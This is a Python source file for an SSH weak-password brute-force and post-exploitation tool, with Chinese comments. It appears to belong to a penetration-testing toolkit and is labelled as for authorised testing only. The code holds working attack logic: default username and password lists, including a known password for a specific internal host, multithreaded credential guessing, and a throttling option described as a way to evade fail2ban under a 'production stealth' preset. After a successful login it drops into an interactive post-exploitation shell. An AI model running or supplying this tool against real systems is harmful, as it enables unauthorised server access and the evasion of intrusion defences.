#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""  
@Project : PycharmProject
@File : ssh_brute.py
@Author : 星澄河阮
@Time : 2026/6/24 11:37  
@脚本说明 : 
SSH 弱口令爆破与后利用工具（多线程优化版）
仅限授权测试使用。
使用方法：
    # 基本爆破（使用 root 用户和 passwd.txt 密码字典）
    python ssh_brute.py -H 192.168.1.100 -PASS passwd.txt

    # 指定用户字典、线程数、超时，并将结果保存到文件
    python ssh_brute.py -H 192.168.1.100 -U users.txt -PASS passwords.txt -t 50 --timeout 5 --output result.txt
"""
import argparse
import logging
import os
import sys
from pathlib import Path

import paramiko  # Round 5:具体异常类型替代 except Exception

from tools.ssh_tools import SSHUtil, try_ssh_login
from tools.dict_loader import load_lines  # R4 通用加载器
from tools.brute_runner import run_brute  # R1 通用主循环
from tools.net_utils import precheck_port  # L1:统一下沉(原本文件用裸 except Exception 太宽)
from tools.result_writer import mask_credential, save_result  # R5 + H1:密码遮蔽
from tools.login_result import LoginStatus

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100  # 与 mysql/redis_brute 对齐(D1)

# Round 1 SSH 字典扩展:与 mysql_brute.PRIORITY_USERS 8 条对齐
# Ubuntu/CentOS/debian/fedora 覆盖云镜像 / VPS 默认账户
# postgres/oracle 覆盖运维混用
# sshd 真的常见 — 但是 paramiko 会 Auth fail,保留
PRIORITY_USERS = (
    'root', 'admin', 'test', 'mysql', 'oracle', 'postgres', 'ubuntu', 'centos',
)
# Round 1:扩 6 → 12,加 woniusales(88.66 已知密码)/ 12345 / postgres
# 12 与 mysql_brute.PRIORITY_PASSES 对齐,便于跨模块 audit
PRIORITY_PASSES = (
    '', 'root', 'admin', '123456', 'password', 'test',
    '12345678', 'qwerty', 'abc123', '654321', 'toor', 'woniusales',
)

# 屏蔽 paramiko 内部日志(包括 banner 错误 traceback):
# 爆破命中后,SSH server 因并发压力拒绝后续连接,paramiko 会从 transport 子线程
# 打出 ERROR 级 traceback,这些是预期副作用,不影响爆破结果。WARNING 挡不住 ERROR。
logging.getLogger("paramiko").setLevel(logging.CRITICAL)


# 本地 load_file 已删(R4) — 改用 dict_loader.load_lines(导入别名)
load_file = load_lines  # 向后兼容老调用方


def scan_target(host, port, users, passwords, threads=10, timeout=3, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, find_all=False, quiet=False):
    """多线程爆破单个目标,返回 [(username, password), ...](R1:走 run_brute)

    D1: try_ssh_login 现在返 LoginResult
    D2: delay 节流下放到 worker 入口(per-worker jitter)
    :param find_all: 是否收集所有弱口令(默认找到一个即停止)
    :param quiet: 是否抑制命中时的终端 print(对齐 mysql_brute Round 6)
    """
    if not precheck_port(host, port, timeout=timeout):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    # Round 1:priority 提到模块常量 PRIORITY_USERS / PRIORITY_PASSES,便于复用 + audit
    ordered_users = list(PRIORITY_USERS) + [u for u in users if u not in PRIORITY_USERS]
    ordered_passes = list(PRIORITY_PASSES) + [p for p in passwords if p not in PRIORITY_PASSES]

    # task tuple: (host, port, user, pwd, timeout, delay) — 6 元
    tasks = [(host, port, user, pwd, timeout, delay)
             for user in ordered_users
             for pwd in ordered_passes]

    ret = run_brute(
        try_login=try_ssh_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors, find_all=find_all,
        host_port_label=f"{host}:{port}",
        suppress_print=quiet,
    )
    # found 元素是 (host, port, user, pwd, timeout, delay),提取 (user, pwd)
    return [(t[2], t[3]) for t in ret["found"]]


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染).

    Round 6:epilog 加 4 场景示例(默认/内网高速/生产隐蔽/默认隐蔽),对齐 mysql_brute.
    """
    epilog = """\
示例 (Round 6 推荐配置):
  ① 默认:           python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt
  ② 内网高速:        python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 30
  ③ 生产隐蔽:        python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 20 --delay 0.2
  ④ 自动化 (无后利用): python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 10 --no-shell --quiet --output result.txt
"""
    parser = argparse.ArgumentParser(
        description="SSH 弱口令爆破与后利用工具 (仅限授权测试)",
        epilog=epilog,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=22, help="SSH 端口 (默认 22)")
    parser.add_argument("-U", "--users", default=None, help="用户名字典文件，不指定仅使用 root")
    parser.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件")
    parser.add_argument("-t", "--threads", type=int, default=10, help="并发线程数 (默认 10;Round 4 实测 88.66 内网 30 线程最优)")
    parser.add_argument("--timeout", type=int, default=10,
                   help="SSH 握手+auth 经常需 5-15s; 慢网建议 15+ (Round 4 实测 5/10/15 接近)")
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数(降低速率避免 fail2ban;Round 4 实测 0.1-0.2s 推荐生产)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help=f"连续协议错误上限(默认 {MAX_ERRORS_DEFAULT},与 mysql/redis_brute 对齐)")
    parser.add_argument("--output", help="保存发现的弱口令到文件")
    parser.add_argument("--all", action="store_true", help="收集所有弱口令而不在找到第一个时停止")
    parser.add_argument("--quiet", action="store_true",
                        help="抑制爆破命中时的终端 print(落盘 + 日志照常;对齐 mysql_brute)")
    parser.add_argument("--no-shell", action="store_true",
                        help="找到弱口令后不进入交互式后利用终端(适合 dispatch / 自动化场景)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")

    return parser


def main():
    parser = build_parser()
    args = parser.parse_args()

    # 统一颜色开关: --no-color 或 NO_COLOR 环境变量 → 关闭
    if args.no_color or os.environ.get("NO_COLOR") is not None:
        from setting.color import set_enabled
        set_enabled(False)

    # 文件存在性检查
    if args.users and not Path(args.users).is_file():
        logger.error(f"用户字典文件不存在: {args.users}")
        sys.exit(1)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(1)

    # 加载用户
    if args.users:
        users = load_file(args.users)
        if not users:
            logger.error("用户字典为空或不存在")
            sys.exit(1)
    else:
        users = ['root']

    # 加载密码
    passwords = load_file(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(1)

    # 执行爆破
    creds = scan_target(
        args.host, args.port, users, passwords,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors, find_all=args.all,
        quiet=args.quiet,
    )

    if not creds:
        return

    # 保存结果(H1:密码遮蔽,对齐 web/redis_brute)
    if args.output:
        for u, p in creds:
            save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
        logger.info(f"结果已保存至 {args.output}")

    # 后利用（默认使用第一个凭据）
    # Round 6: --no-shell 跳过交互(适合 dispatch / 自动化)
    if args.no_shell:
        logger.info(f"共发现 {len(creds)} 组弱口令(已用 --no-shell 跳过后利用)")
        return

    print(f"\n共发现 {len(creds)} 组弱口令，将使用第一组进行后利用。")
    choice = input("是否进入后利用终端？(y/n): ").strip().lower()
    if choice == 'y':
        username, password = creds[0]
        try:
            ssh = SSHUtil(args.host, args.port, username, password, timeout=args.timeout)
            ssh.run_menu()
            ssh.close()
        except (paramiko.AuthenticationException, paramiko.SSHException, OSError) as e:
            # Round 5:由具体异常替代 except Exception,与项目其他爆破模块对齐
            logger.error(f"后利用连接失败: {type(e).__name__}: {e}")
        except Exception as e:
            logger.error(f"后利用未知异常: {type(e).__name__}: {e}")


if __name__ == "__main__":
    main()